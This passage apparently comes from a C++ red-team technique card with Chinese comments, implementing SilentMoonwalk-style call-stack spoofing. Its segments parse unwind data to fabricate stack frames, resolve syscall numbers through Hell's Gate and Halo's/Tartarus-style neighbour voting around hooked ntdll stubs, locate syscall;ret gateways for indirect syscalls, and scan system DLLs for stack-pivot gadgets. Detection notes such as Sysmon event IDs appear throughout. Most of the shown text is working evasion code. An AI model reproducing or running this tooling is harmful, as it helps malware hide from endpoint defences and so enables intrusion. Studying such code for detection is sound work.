    if (!h) { emitLog(2, "WARN", "frame.reject", 3, "module load failed: " + modLower); throw CardError(3, "E_VERIFY", "module load failed: " + modLower); }
    wchar_t full[MAX_PATH]{}; std::wstring fileName; DWORD got = GetModuleFileNameW(h, full, MAX_PATH);
    if (got == 0 || got >= MAX_PATH || !startsWithSys32(std::wstring(full, got), fileName)) {
        emitLog(2, "WARN", "frame.reject", 3, "module outside System32 root: " + modLower);
        throw CardError(3, "E_VERIFY", "module path not directly in System32");
    }
    ModView mv; initModView(h, modLower, mv); auto ins = cache.emplace(modLower, mv); return ins.first->second;
}
const RUNTIME_FUNCTION* findRfInView(const ModView& m, uint64_t va) {  // 二分定位覆盖 va 的 RUNTIME_FUNCTION
    if (va < m.base || va - m.base >= m.size) return nullptr;
    uint32_t rva = static_cast<uint32_t>(va - m.base); size_t lo = 0, hi = m.rfCount;
    while (lo < hi) { size_t mid = lo + (hi - lo) / 2;  // 查找最后一个 BeginAddress <= rva 的表项
        if (m.rf[mid].BeginAddress <= rva) lo = mid + 1; else hi = mid; }
    if (lo == 0) return nullptr; const RUNTIME_FUNCTION* r = &m.rf[lo - 1];  // 再核对 EndAddress 半开区间
    return (rva >= r->BeginAddress && rva < r->EndAddress) ? r : nullptr;
}
bool safeUnwind(CONTEXT& ctx, PRUNTIME_FUNCTION rf, uint64_t imageBase) {  // SEH 保护单帧展开；函数内只放 POD 避免 C2712
    DWORD64 est = 0; bool ok = false;  // EstablisherFrame 输出槽；不调用异常处理器（UNW_FLAG_NHANDLER=0）
    __try { g_pfnUnwind(0, imageBase, ctx.Rip, rf, &ctx, &est, nullptr); ok = true; }
    __except (EXCEPTION_EXECUTE_HANDLER) { ok = false; }  // 读取栈槽异常时返回 false，由上层映射为 E_VERIFY
    return ok;
}
struct FrameInfo {  // 通过模型与真实 RtlVirtualUnwind 双重核对的一帧布局
    std::string label; uint64_t imageBase = 0, retAddr = 0, frameBytes = 0;
    uint32_t beginRva = 0, endRva = 0, unwindRva = 0;
    bool hasRbpSlot = false; int64_t rbpSlotRel = 0;  // rbpSlotRel 相对展开起始 body RSP；返回槽恒在 body RSP + frameBytes
};
```
条件：见卡头前提；仅对原生 AMD64 映像建视图，异常目录必须非空且字节数为 12 的倍数，`loadModuleView` 仅缓存 System32 根目录下的模块且进程退出前不卸载。
检测/噪声：读取已加载模块内存不触发跨进程 API；未加载模块经 `LoadLibraryExW` 加载会产生 Sysmon EID 7（Image Loaded）与映像加载内核回调，`.pdata` 异常或路径不合规记 `frame.reject` 并退出 3（`E_VERIFY`）。

### 6. `UNWIND_INFO` 线性槽位模型与真实 `RtlVirtualUnwind` 探针

`parseUnwindModel` 按逆序 prolog 数组模拟展开指针相对 `body RSP` 的偏移 `rspOff`：初值为 0，遇 `ALLOC_*` 累加分配量，遇 `PUSH_NONVOL` 先把当前 `rspOff` 记为该寄存器的槽位偏移再前进 8 字节；结束时 `rspOff` 即总帧调整量 `B`，返回槽位于 `body RSP + B`，`RtlVirtualUnwind` 展开完返回槽后的下一帧 `Rsp` 为 `body RSP + B + 8`。`probeUnwindAgrees` 用哨兵值在 64 KiB 本地临时缓冲上运行真实 `RtlVirtualUnwind`，要求返回点映射回同一表项且 OS 算出的 `Rip`/`Rsp`/`Rbp` 与模型逐项一致。

```cpp
// SilentMoonwalk栈帧构造.cpp 第 6/16 段：UNWIND_INFO 线性槽位模型与真实 RtlVirtualUnwind 探针
bool readQBounds(uint64_t addr, uint64_t lo, uint64_t hi, uint64_t& out) {  // 仅当完整 8 字节在 [lo,hi] 内才读取
    if ((addr & 7) != 0 || addr < lo || addr > hi || hi - addr < 8) return false;
    std::memcpy(&out, reinterpret_cast<const void*>(addr), 8); return true;
}
bool unwindStep(CONTEXT& ctx, uint64_t lo, uint64_t hi) {  // 展开一步：非叶交 RtlVirtualUnwind，无表项按叶函数弹栈
    if (ctx.Rsp < lo || ctx.Rsp >= hi || (ctx.Rsp & 7) != 0) return false;  // 展开前栈指针必须在预留区内且 8 对齐
    DWORD64 imgBase = 0; PRUNTIME_FUNCTION rf = g_pfnLookup(ctx.Rip, &imgBase, nullptr);
    if (!rf) { uint64_t rip = 0; if (!readQBounds(ctx.Rsp, lo, hi, rip)) return false; ctx.Rip = rip; ctx.Rsp += 8; return true; }
    if (!safeUnwind(ctx, rf, imgBase)) return false;  // SEH 捕获展开期内存异常
    return ctx.Rsp >= lo && ctx.Rsp <= hi && (ctx.Rsp & 7) == 0;  // 展开后 RSP 不得跑出预留区
}
bool parseUnwindModel(const ModView& m, const RUNTIME_FUNCTION* rf, FrameInfo& fi, std::string& why) {
    why.clear();  // 进入即清空失败原因文本，供 frame.reject 日志引用
    if (rf->BeginAddress >= rf->EndAddress || rf->EndAddress > m.size ||
        static_cast<uint64_t>(rf->UnwindData) + 4 > m.size) { why = "rf/unwind rva out of image"; return false; }
    const UwInfo* uw = reinterpret_cast<const UwInfo*>(m.base + rf->UnwindData);
    uint32_t n = uw->CountOfCodes;  // 2 字节 slot 总数（含多 slot 指令的附加槽）
    if (static_cast<uint64_t>(rf->UnwindData) + 4 + static_cast<uint64_t>(n) * 2 > m.size) { why = "codes exceed image"; return false; }
    if (uw->Version != 1 && uw->Version != 2) { why = "unwind version not 1/2"; return false; }
    if ((uw->Flags & kUnwFlagChainInfo) != 0) { why = "CHAININFO rejected"; return false; }  // 链式表项保守拒绝
    const uint8_t* raw = reinterpret_cast<const uint8_t*>(uw) + 4;  // UNWIND_CODE 数组字节起点（偏移 4）
    int64_t rspOff = 0, rbpRel = 0; bool hasRbp = false;  // rspOff 为当前恢复槽相对 body RSP 的字节偏移
    for (uint32_t i = 0; i < n; ) {
        UwCode c{}; std::memcpy(&c, raw + static_cast<size_t>(i) * 2, 2);  // 按 2 字节拷贝避免未对齐访问
        uint8_t op = c.UnwindOp, info = c.OpInfo;
        if (op == kUwPushNonVol) {  // 非易失寄存器恢复：当前偏移即槽位，随后栈指针前进 8
            if (info == 4) { why = "push rsp invalid"; return false; }  // OpInfo 4 是 RSP，合法展开不会出现
            if (info == 5) { hasRbp = true; rbpRel = rspOff; }  // 多次保存 RBP 时数组后项覆盖前项
            rspOff += 8; i += 1;
        } else if (op == kUwAllocSmall) {
            rspOff += static_cast<int64_t>(info) * 8 + 8; i += 1;  // 小分配：OpInfo*8+8 字节
        } else if (op == kUwAllocLarge) {
            if (info == 0) {  // 附加 1 槽：值为分配字节数除以 8
                if (i + 1 >= n) { why = "alloc large truncated"; return false; }
                uint16_t w = 0; std::memcpy(&w, raw + static_cast<size_t>(i + 1) * 2, 2);
                rspOff += static_cast<int64_t>(w) * 8; i += 2;
            } else if (info == 1) {  // 附加 2 槽：合成 32 位原始分配字节数
                if (i + 2 >= n) { why = "alloc large32 truncated"; return false; }
                uint16_t lo16 = 0, hi16 = 0; std::memcpy(&lo16, raw + static_cast<size_t>(i + 1) * 2, 2);
                std::memcpy(&hi16, raw + static_cast<size_t>(i + 2) * 2, 2);
                rspOff += static_cast<int64_t>((static_cast<uint32_t>(hi16) << 16) | lo16); i += 3;
            } else { why = "alloc large opinfo>1"; return false; }
        } else if (op == kUwSetFpReg) {
            why = "SET_FPREG not modeled"; return false;  // 帧指针帧不按线性 RSP 展开，保守拒绝
        } else if (op == kUwSaveNonVol || op == kUwSaveXmm128) {
            if (i + 1 >= n) { why = "save op truncated"; return false; }
            if (op == kUwSaveNonVol && info == 5) { why = "rbp saved by mov"; return false; }  // 非 push 槽位，拒绝
            i += 2;  // SAVE 系列不改变展开后的 RSP 恢复总量，只消费 slot
        } else if (op == kUwSaveNonVolBig || op == kUwSaveXmm128Big) {
            if (i + 2 >= n) { why = "save big truncated"; return false; }
            if (op == kUwSaveNonVolBig && info == 5) { why = "rbp big saved by mov"; return false; }
            i += 3;
        } else if (op == kUwPushMachFrame) {
            if (info > 1) { why = "mach frame opinfo invalid"; return false; }
            rspOff += (info == 0 ? 40 : 48); i += 1;  // 机器帧 40（无错误码）或 48（含错误码）字节
        } else {  // UWOP_EPILOG(6)、SPARE_CODE(7) 与未知 opcode 一律拒绝，不跳过凑数
            why = "unsupported unwind op: " + std::to_string(op); return false;
        }
        if (rspOff > 16384) { why = "frame exceeds 16 KiB probe cap"; return false; }  // 限制帧尺寸防溢出与超大帧
    }
    if (hasRbp && (rbpRel < 0 || rbpRel + 8 > rspOff)) { why = "rbp slot outside frame"; return false; }
    fi.imageBase = m.base; fi.beginRva = rf->BeginAddress; fi.endRva = rf->EndAddress; fi.unwindRva = rf->UnwindData;
    fi.frameBytes = static_cast<uint64_t>(rspOff); fi.hasRbpSlot = hasRbp; fi.rbpSlotRel = rbpRel;  // 写入模型结果
    return true;
}
bool probeUnwindAgrees(const ModView& m, const RUNTIME_FUNCTION* rf, uint64_t candAddr, const FrameInfo& fi) {
    DWORD64 ib = 0;  // 先验证候选返回地址经系统 RtlLookupFunctionEntry 查回同一个函数表项
    PRUNTIME_FUNCTION rf2 = g_pfnLookup(candAddr, &ib, nullptr);
    if (!rf2 || ib != m.base || rf2->BeginAddress != rf->BeginAddress || rf2->EndAddress != rf->EndAddress) return false;
    std::vector<uint8_t> mem(65536, 0);  // 64 KiB 本地临时栈缓冲：不写真实线程栈，仅在此验证 OS 展开公式
    uint64_t bufLo = (reinterpret_cast<uint64_t>(mem.data()) + 15ULL) & ~15ULL;  // 16 字节对齐起点
    uint64_t bodyRsp = bufLo + 16384;  // body RSP 上方留足 16 KiB 以上空间容纳帧槽与返回槽
    const uint64_t kRetSent = 0x1234567887654321ULL, kRbpSent = 0x1111222233334444ULL, kOldRbp = 0x5555666677778888ULL;
    std::memcpy(reinterpret_cast<void*>(bodyRsp + fi.frameBytes), &kRetSent, 8);  // 模型预测的返回地址槽写哨兵
    if (fi.hasRbpSlot) std::memcpy(reinterpret_cast<void*>(bodyRsp + static_cast<uint64_t>(fi.rbpSlotRel)), &kRbpSent, 8);
    CONTEXT ctx; g_pfnCapture(&ctx);  // 先取真实 CONTEXT 获得合法段寄存器与标志位，再覆盖三要素
    ctx.Rip = candAddr; ctx.Rsp = bodyRsp; ctx.Rbp = kOldRbp;
    if (!safeUnwind(ctx, const_cast<PRUNTIME_FUNCTION>(rf), m.base)) return false;  // API 参数声明非 const，表项本身只读
    uint64_t wantRbp = fi.hasRbpSlot ? kRbpSent : kOldRbp;  // 有 RBP 槽则恢复哨兵，否则保持进入时 RBP
    return ctx.Rip == kRetSent && ctx.Rsp == bodyRsp + fi.frameBytes + 8 && ctx.Rbp == wantRbp;  // 三者须与模型完全一致
}
```
条件：见卡头前提；仅接受 `Version` 为 1 或 2、非 `CHAININFO`、不含 `SET_FPREG`/`EPILOG`/RBP `SAVE_NONVOL` 且总栈调整量不超过 16 KiB 的线性 `UNWIND_INFO`。
检测/噪声：探针只在堆上临时缓冲执行 `RtlLookupFunctionEntry`/`RtlVirtualUnwind`，不修改目标模块代码或线程栈、不触发系统调用；所有 `UNWIND_INFO` 版本、opcode、链式表项拒绝都在正式切换前发生。

### 7. 候选函数装载、返回点字节筛选与列表解析

`looksLikeEpilogue` 用文档列出的尾声特征（`ret`、`ret n`、`rep ret`、直接/间接 `jmp`、`add rsp` 收尾序列）先剔除明显尾声字节；`resolveFrame` 从 `BeginAddress + SizeOfProlog` 起扫描 `E8 rel32` 与 `FF 15 disp32` 调用指令的下一条指令地址，只有同时满足 `.pdata` 同表项归属与 `RtlVirtualUnwind` 哨兵探针一致的地址才作为 `FrameInfo.retAddr`，日志只输出相对 RVA。`resolveFrameList` 按 `<FAKE_FRAME_FUNCS>` 顺序取前 `<STACK_SPOOF_DEPTH>` 项（内层在前、外层在后）。

```cpp
// SilentMoonwalk栈帧构造.cpp 第 7/16 段：候选函数装载、返回点字节筛选与列表解析
bool looksLikeEpilogue(const uint8_t* p, size_t avail) {  // 返回 true 表示该地址字节像尾声或不适合当返回点
    if (avail < 8) return true;  // 距函数 EndAddress 不足 8 字节的尾部候选直接跳过，避免越界预读
    uint8_t b0 = p[0];
    if (b0 == 0xC3 || b0 == 0xC2 || b0 == 0xF3 || b0 == 0xE9 || b0 == 0xEB || b0 == 0xFF) return true;  // ret/jmp 前缀
    if (b0 == 0x48 && (p[1] == 0x83 || p[1] == 0x81) && p[2] == 0xC4) return true;  // add rsp, imm8/32 常见栈恢复开头
    if (b0 == 0x41 && p[1] == 0xFF) return true;  // rex.b jmp reg 尾部间接跳转形式
    return false;
}
FrameInfo resolveFrame(const std::string& modLower, const std::string& fnName, int idx) {
    const ModView& m = loadModuleView(modLower);  // 加载/取得 System32 模块视图（已核对 AMD64 与 .pdata %12）
    std::string label = modLower + "!" + fnName; FARPROC pr = GetProcAddress(m.h, fnName.c_str());
    if (!pr) { emitLog(2, "WARN", "frame.reject", 3, "export not found: " + label); throw CardError(3, "E_VERIFY", "export missing: " + label); }
    uint64_t fnVa = reinterpret_cast<uint64_t>(pr); DWORD64 ib = 0;  // 导出地址必须落在本模块内且非转发器字符串
    PRUNTIME_FUNCTION rf = findRfInView(m, fnVa);
    if (!rf || fnVa < m.base || fnVa - m.base >= m.size) {
        emitLog(2, "WARN", "frame.reject", 3, "export not covered by .pdata: " + label); throw CardError(3, "E_VERIFY", "leaf or forwarder export: " + label);
    }
    PRUNTIME_FUNCTION rfSys = g_pfnLookup(fnVa, &ib, nullptr);  // 系统查表结果须与本地 .pdata 二分结果一致
    if (!rfSys || ib != m.base || rfSys->BeginAddress != rf->BeginAddress) {
        emitLog(2, "WARN", "frame.reject", 3, "RtlLookupFunctionEntry mismatch: " + label); throw CardError(3, "E_VERIFY", "pdata lookup mismatch");
    }
    FrameInfo base; std::string why;
    if (!parseUnwindModel(m, rf, base, why)) {
        emitLog(2, "WARN", "frame.reject", 3, "unwind model reject: " + label + " reason=" + why); throw CardError(3, "E_VERIFY", "unwind model reject: " + why);
    }
    const UwInfo* uw = reinterpret_cast<const UwInfo*>(m.base + rf->UnwindData);  // 模型已校验头与 Codes 范围
    uint32_t startOff = rf->BeginAddress + uw->SizeOfProlog;  // 跳过 prolog，候选返回点不得落在 prolog 内
    if (startOff >= rf->EndAddress) {
        emitLog(2, "WARN", "frame.reject", 3, "function shorter than prolog: " + label); throw CardError(3, "E_VERIFY", "empty body after prolog");
    }
    const uint8_t* code = reinterpret_cast<const uint8_t*>(m.base + rf->BeginAddress);  // 函数机器码只读指针
    for (uint32_t off = startOff; off < rf->EndAddress; ++off) {
        uint8_t op = code[off - rf->BeginAddress]; uint32_t next = 0;  // off 相对模块映像基址的候选指令 RVA
        if (op == 0xE8 && static_cast<uint64_t>(off) + 5 < rf->EndAddress) next = off + 5;  // call rel32 的下一条指令
        else if (op == 0xFF && static_cast<uint64_t>(off) + 6 < rf->EndAddress &&
                 code[off - rf->BeginAddress + 1] == 0x15) next = off + 6;  // call qword ptr [rip+disp32] 的下一条指令
        else continue;  // 非本卡识别的调用编码不取其后续字节（其他指令地址也可合法，保守只用明确 call 点）
        if (next >= rf->EndAddress) continue;  // 返回点必须仍属于本函数 [BeginAddress, EndAddress) 区间
        const uint8_t* np = reinterpret_cast<const uint8_t*>(m.base + next);
        if (looksLikeEpilogue(np, m.size - next)) continue;  // 跳过尾声指令起始字节
        FrameInfo cand = base; cand.label = label; cand.retAddr = m.base + next;
        if (!probeUnwindAgrees(m, rf, cand.retAddr, cand)) continue;  // 必须经真实 RtlVirtualUnwind 验证与模型一致
        emitLog(1, "INFO", "frame.resolved", 0, "frame " + std::to_string(idx) + ": " + label +
            " frame_bytes=" + fmtHex(cand.frameBytes) + " rbp_slot=" + (cand.hasRbpSlot ? "yes" : "no") +
            " ret_rva=" + fmtHex(cand.retAddr - m.base));  // 只记 RVA 不记绝对加载基址
        return cand;
    }
    emitLog(2, "WARN", "frame.reject", 3, "no verified body return point: " + label);  // 扫描完仍无可靠候选即失败关闭
    throw CardError(3, "E_VERIFY", "no verified return point for " + label);
}
std::vector<FrameInfo> resolveFrameList() {  // 取 <FAKE_FRAME_FUNCS> 前 depth 项依次解析（内层在前、外层在后）
    std::vector<std::pair<std::string, std::string>> items;
    if (!splitFrameList(g_cfg.fakeFuncs, items)) throw CardError(1, "E_ARG", "fake_frame_funcs format/count invalid");
    std::vector<FrameInfo> out;  // 顺序即合成栈从内到外的展开顺序，不做字典序重排
    for (int i = 0; i < g_cfg.depth && i < static_cast<int>(items.size()); ++i) {
        out.push_back(resolveFrame(items[static_cast<size_t>(i)].first, items[static_cast<size_t>(i)].second, i));
    }
    if (out.empty()) throw CardError(1, "E_ARG", "no frame resolved");  // depth>=1 由 loadConfig 保证，双保险
    return out;
}
```
条件：见卡头前提；`<FAKE_FRAME_FUNCS>` 中的模块须位于 System32 根目录、导出被 `.pdata` 覆盖且不是叶函数/转发器；默认的 `BaseThreadInitThunk` 与 `RtlUserThreadStart` 须各自找到至少一个探针一致的函数体返回点。
检测/噪声：默认两个模块均已随进程加载，不产生额外映像加载事件；若 `<FAKE_FRAME_FUNCS>` 指定未加载的 System32 DLL，`LoadLibraryExW` 会触发 Sysmon EID 7 与 DLL 加载遥测，解析失败记 `frame.reject` 并以退出码 3 终止。

### 8. SSN 解析（Hell's Gate + 邻居投票）与 ntdll 网关定位

本段实现兼容 R-C2X-208–211 组合的 SSN/网关层：目标 `Nt*` 入口符合 `4C 8B D1 B8 imm16 00 00` 时直接读取 SSN（Hell's Gate）；入口被跳转钩子覆盖时在 ntdll 已排序 `Nt*` 导出桩集合内按字节距离/桩间距推算邻居 SSN 并做多数投票，要求至少 2 票一致且桩间距落在 `0x10–0x40` 的 8 倍数范围。网关 `GateAddr` 优先取目标桩前 32 字节内自身的 `0F 05 C3`（`syscall; ret`），保证 `syscall` RIP 所在桩与 `eax` SSN 一致；目标桩内网关被破坏时才借干净邻居桩网关并记 `gate.borrow`。

```cpp
// SilentMoonwalk栈帧构造.cpp 第 8/16 段：SSN 解析与 ntdll syscall;ret 网关定位
struct SsnGateInfo {  // 间接系统调用所需的 SSN、执行网关与诊断标志
    uint32_t ssn = 0; uint64_t gateAddr = 0, stubAddr = 0;
    bool hooked = false, borrowed = false; std::string method;
};
bool cleanStubSsn(uint64_t va, const ModView& m, uint16_t& ssn) {  // 读取干净 Nt* 桩的 Hell's Gate 特征并校验范围
    if (va < m.base || va - m.base > m.size || m.size - static_cast<uint32_t>(va - m.base) < 8) return false;
    const uint8_t* p = reinterpret_cast<const uint8_t*>(va);  // 已限定在 ntdll 映像范围内
    if (p[0] != 0x4C || p[1] != 0x8B || p[2] != 0xD1 || p[3] != 0xB8 || p[6] != 0x00 || p[7] != 0x00) return false;
    ssn = static_cast<uint16_t>(p[4] | (static_cast<uint16_t>(p[5]) << 8));  // mov eax, imm16 小端立即数
    return true;
}
uint64_t findGateInStub(uint64_t stubVa, const ModView& m) {  // 在桩前 32 字节内定位 0F 05 C3（syscall; ret）
    if (stubVa < m.base || stubVa - m.base > m.size || m.size - static_cast<uint32_t>(stubVa - m.base) < 32) return 0;
    const uint8_t* p = reinterpret_cast<const uint8_t*>(stubVa);
    for (size_t i = 0; i + 3 <= 32; ++i) if (p[i] == 0x0F && p[i + 1] == 0x05 && p[i + 2] == 0xC3) return stubVa + i;
    return 0;  // 返回地址指向 syscall 指令首字节，ntdll 内 ret 紧跟其后
}
SsnGateInfo resolveSsnAndGate(const std::string& fnName) {  // 求白名单 Nt* 导出的 SSN 与执行用 syscall 网关
    SsnGateInfo info; const ModView& m = loadModuleView("ntdll.dll");  // 复用已校验 AMD64/.pdata 的 ntdll 视图
    info.stubAddr = reinterpret_cast<uint64_t>(GetProcAddress(m.h, fnName.c_str()));
    if (!info.stubAddr || info.stubAddr < m.base || info.stubAddr - m.base >= m.size) {
        throw CardError(3, "E_VERIFY", "target Nt export not in ntdll image");
    }
    const auto* dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(m.base);
    const auto* nt = reinterpret_cast<const IMAGE_NT_HEADERS64*>(m.base + dos->e_lfanew);
    const auto& ed = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];  // 导出目录目录项 0
    if (ed.VirtualAddress == 0 || static_cast<uint64_t>(ed.VirtualAddress) + sizeof(IMAGE_EXPORT_DIRECTORY) > m.size)
        throw CardError(3, "E_VERIFY", "ntdll export directory invalid");
    const auto* exp = reinterpret_cast<const IMAGE_EXPORT_DIRECTORY*>(m.base + ed.VirtualAddress);
    if (static_cast<uint64_t>(exp->AddressOfNames) + 4ULL * exp->NumberOfNames > m.size ||
        static_cast<uint64_t>(exp->AddressOfNameOrdinals) + 2ULL * exp->NumberOfNames > m.size ||
        static_cast<uint64_t>(exp->AddressOfFunctions) + 4ULL * exp->NumberOfFunctions > m.size)
        throw CardError(3, "E_VERIFY", "ntdll export tables out of bounds");
    const auto* names = reinterpret_cast<const uint32_t*>(m.base + exp->AddressOfNames);
    const auto* ords = reinterpret_cast<const uint16_t*>(m.base + exp->AddressOfNameOrdinals);
    const auto* funcs = reinterpret_cast<const uint32_t*>(m.base + exp->AddressOfFunctions);
    std::vector<uint64_t> ntStubs;  // 收集 ntdll 中以 "Nt" 开头的非转发器导出函数地址并排序
    for (uint32_t i = 0; i < exp->NumberOfNames; ++i) {
        uint32_t nr = names[i]; if (nr >= m.size || m.size - nr < 3) continue;  // 名字至少含 'N','t','\0'
        const char* nm = reinterpret_cast<const char*>(m.base + nr);
        if (nm[0] != 'N' || nm[1] != 't') continue;
        uint16_t ord = ords[i]; if (ord >= exp->NumberOfFunctions) continue;
        uint32_t fr = funcs[ord];  // 排除指向导出目录字符串区的转发器导出
        if (fr < m.size && (fr < ed.VirtualAddress || fr >= ed.VirtualAddress + ed.Size)) ntStubs.push_back(m.base + fr);
    }
    std::sort(ntStubs.begin(), ntStubs.end()); ntStubs.erase(std::unique(ntStubs.begin(), ntStubs.end()), ntStubs.end());
    std::vector<std::pair<uint64_t, uint16_t>> clean;  // (桩地址, SSN) 升序列表，供间距统计与邻居查找
    for (uint64_t va : ntStubs) { uint16_t s = 0; if (cleanStubSsn(va, m, s)) clean.emplace_back(va, s); }
    std::map<uint64_t, int> strideVotes;  // 统计相邻干净桩的 SSN 单位字节间距众数
    for (size_t i = 1; i < clean.size(); ++i) {
        int64_t ds = static_cast<int64_t>(clean[i].second) - static_cast<int64_t>(clean[i - 1].second);
        uint64_t dr = clean[i].first - clean[i - 1].first;
        if (ds >= 1 && ds <= 16 && dr % static_cast<uint64_t>(ds) == 0) {
            uint64_t s = dr / static_cast<uint64_t>(ds);
            if (s >= 0x10 && s <= 0x40 && s % 8 == 0) ++strideVotes[s];
        }
    }
    uint64_t stride = 0x20; int bestSv = 0;  // 默认 32 字节步长；有统计票时取最高票间距
    for (const auto& kv : strideVotes) if (kv.second > bestSv) { bestSv = kv.second; stride = kv.first; }
    uint16_t directSsn = 0; uint32_t targetSsn = 0;
    if (cleanStubSsn(info.stubAddr, m, directSsn)) {  // 入口未被钩子覆盖：Hell's Gate 直读 SSN
        targetSsn = directSsn; info.hooked = false; info.method = "hellsgate";
    } else {  // 入口被 E9/FF25/EB/CC 等覆盖：Halo's/Tartarus 邻居距离投票
        info.hooked = true; info.method = "neighbor";
        emitLog(2, "WARN", "ssn.neighbor", 0, "target Nt stub prologue hooked; resolving via clean neighbors");
        std::map<int64_t, int> votes;  // key 为推算出的目标 SSN 候选，value 为支持票数
        for (const auto& c : clean) {
            int64_t dr = static_cast<int64_t>(c.first) - static_cast<int64_t>(info.stubAddr);  // 邻居相对目标字节差
            if (dr == 0) continue; uint64_t adr = dr > 0 ? static_cast<uint64_t>(dr) : static_cast<uint64_t>(-dr);
            if (adr > 8192) continue;  // 只参考目标 ±8 KiB 内的邻近桩，避免跨空洞外推
            int64_t off = dr > 0 ? static_cast<int64_t>((adr + stride / 2) / stride) : -static_cast<int64_t>((adr + stride / 2) / stride);
            if (off == 0 || off < -256 || off > 256) continue;  // 换算桩序号距离限制在 ±256 内
            int64_t cand = static_cast<int64_t>(c.second) - off;  // 高地址邻居 SSN 更高，故减去距离偏移
            if (cand >= 0 && cand <= 0xFFFF) ++votes[cand];
        }
        int bestVotes = 0; int64_t bestCand = -1;  // 选出票数最高的 SSN 候选并要求至少 2 个独立邻居支持
        for (const auto& kv : votes) if (kv.second > bestVotes) { bestVotes = kv.second; bestCand = kv.first; }
        if (bestVotes < 2 || bestCand < 0) throw CardError(3, "E_VERIFY", "neighbor SSN vote failed (need >=2 votes)");
        targetSsn = static_cast<uint32_t>(bestCand);
    }
    info.ssn = targetSsn; info.gateAddr = findGateInStub(info.stubAddr, m);  // 优先用目标 Nt* 自己的 0F 05 C3 网关
    if (info.gateAddr != 0) {
        emitLog(1, "INFO", "gate.located", 0, "gate in target stub rva=" + fmtHex(info.gateAddr - m.base) + " borrow=0");
    } else {  // 目标桩内 syscall;ret 被破坏时才借干净邻居网关，并显式告警 RIP 桩 SSN 与 eax 不一致
        for (const auto& c : clean) { info.gateAddr = findGateInStub(c.first, m); if (info.gateAddr) break; }
        if (!info.gateAddr) throw CardError(3, "E_VERIFY", "no 0F05C3 gate found in ntdll clean stubs");
        info.borrowed = true; emitLog(2, "WARN", "gate.borrow", 3, "target syscall;ret damaged; borrowing neighbor gate (RIP stub SSN mismatch)");
    }
    emitLog(1, "INFO", "ssn.resolved", 0, fnName + " ssn=" + fmtHex(info.ssn) + " method=" + info.method +
        " hooked=" + (info.hooked ? "1" : "0") + " borrowed_gate=" + (info.borrowed ? "1" : "0"));
    return info;
}
```
条件：见卡头前提；目标仅限白名单 `NtQueryInformationProcess` 或 `NtClose`；邻居投票须满足间距在 `0x10–0x40` 的 8 倍数、距离不超过 ±256 桩且至少 2 票一致，全部失败退出 3（`E_VERIFY`），绝不回退 Win32 API。
检测/噪声：只读 `ntdll` 导出表与代码字节，不改内存保护、不解钩、不写 `ntdll`；借邻居网关时 `gate.borrow` 自身即提示「`syscall` RIP 所属桩的 `mov eax` SSN 与执行时 `eax` 不一致」这一检测判据。

### 9. `.pdata` 覆盖区内的 `pop rsp` / `add rsp, X` gadget 搜索

合成帧返回点与桥接 gadget 的地址都必须落在 `.pdata` 有覆盖的函数区间内。`isExecCommitted` 逐页核对 `MEM_COMMIT` 与可执行页保护属性，`findGadgets` 只在 `ntdll.dll`/`kernel32.dll`/`kernelbase.dll` 的每个 `RUNTIME_FUNCTION` `[BeginAddress, EndAddress)` 字节范围内匹配 `5C C3` 与 `48 83 C4 XX C3`（要求 `XX % 16 == 8`，使桥接完成后 `RSP % 16 == 8`），并用 `RtlLookupFunctionEntry` 复核覆盖关系。匹配到的 `pop rsp` 与 `add rsp` 分别通过 `g_ctx.PopRspGadget` 和合成栈桥接字使用；`--pivot rtlrestore` 不依赖这两个 gadget，缺失时仅告警不终止。

```cpp
// SilentMoonwalk栈帧构造.cpp 第 9/16 段：.pdata 覆盖区内的栈切换 gadget 搜索
struct GadgetSet {  // 栈切换 gadget 地址与相对模块 RVA（日志只用 RVA）
    uint64_t popRsp = 0, addRsp = 0; uint8_t addImm = 0; uint64_t popRva = 0, addRva = 0;
};
bool isExecCommitted(uint64_t addr) {  // 校验候选 gadget 所在页已提交且具备可执行属性
    MEMORY_BASIC_INFORMATION mbi{}; if (!VirtualQuery(reinterpret_cast<const void*>(addr), &mbi, sizeof(mbi))) return false;
    if (mbi.State != MEM_COMMIT || (mbi.Protect & (PAGE_GUARD | PAGE_NOACCESS)) != 0) return false;
    DWORD p = mbi.Protect & 0xFF;  // 只看基础保护码位
    return p == PAGE_EXECUTE || p == PAGE_EXECUTE_READ || p == PAGE_EXECUTE_READWRITE || p == PAGE_EXECUTE_WRITECOPY;
}
bool gadgetLookupOk(uint64_t addr, uint64_t modBase) {  // 确认地址被系统 RtlLookupFunctionEntry 映射到同一模块
    DWORD64 ib = 0; PRUNTIME_FUNCTION rf = g_pfnLookup(addr, &ib, nullptr);  // 非空即存在 RUNTIME_FUNCTION 覆盖
    return rf != nullptr && ib == modBase;
}
GadgetSet findGadgets(bool required) {  // required=true 时找不到任一 gadget 即退出 3；rtlrestore 传 false
    const char* mods[3] = {"ntdll.dll", "kernel32.dll", "kernelbase.dll"};  // 固定扫描三个系统核心模块
    GadgetSet gs;
    for (int mi = 0; mi < 3 && (gs.popRsp == 0 || gs.addRsp == 0); ++mi) {
        const ModView& m = loadModuleView(mods[mi]);  // 只扫描 System32 模块，排除工作目录劫持 DLL
        for (size_t ri = 0; ri < m.rfCount && (gs.popRsp == 0 || gs.addRsp == 0); ++ri) {
            const RUNTIME_FUNCTION& rf = m.rf[ri];
            if (rf.EndAddress <= rf.BeginAddress || rf.EndAddress - rf.BeginAddress < 5 || rf.EndAddress > m.size) continue;
            const uint8_t* lo = reinterpret_cast<const uint8_t*>(m.base + rf.BeginAddress);  // 当前表项函数字节起点
            size_t span = rf.EndAddress - rf.BeginAddress;  // 只在 [Begin, End) 半开区间内按偏移扫描
            for (size_t off = 0; off + 5 <= span && (gs.popRsp == 0 || gs.addRsp == 0); ++off) {
                uint64_t va = reinterpret_cast<uint64_t>(lo + off);  // 候选字节序列起始 VA
                if (gs.popRsp == 0 && lo[off] == 0x5C && lo[off + 1] == 0xC3) {  // pop rsp; ret（5C C3）
                    if (gadgetLookupOk(va, m.base) && isExecCommitted(va)) {  // 双核对 .pdata 与可执行页
                        gs.popRsp = va; gs.popRva = va - m.base;
                        emitLog(1, "INFO", "gadget.located", 0, "kind=pop_rsp mod=" + m.label + " rva=" + fmtHex(gs.popRva));
                    }
                } else if (gs.addRsp == 0 && lo[off] == 0x48 && lo[off + 1] == 0x83 && lo[off + 2] == 0xC4 && lo[off + 4] == 0xC3) {
                    uint8_t x = lo[off + 3];  // add rsp, X; ret（48 83 C4 XX C3）的 imm8
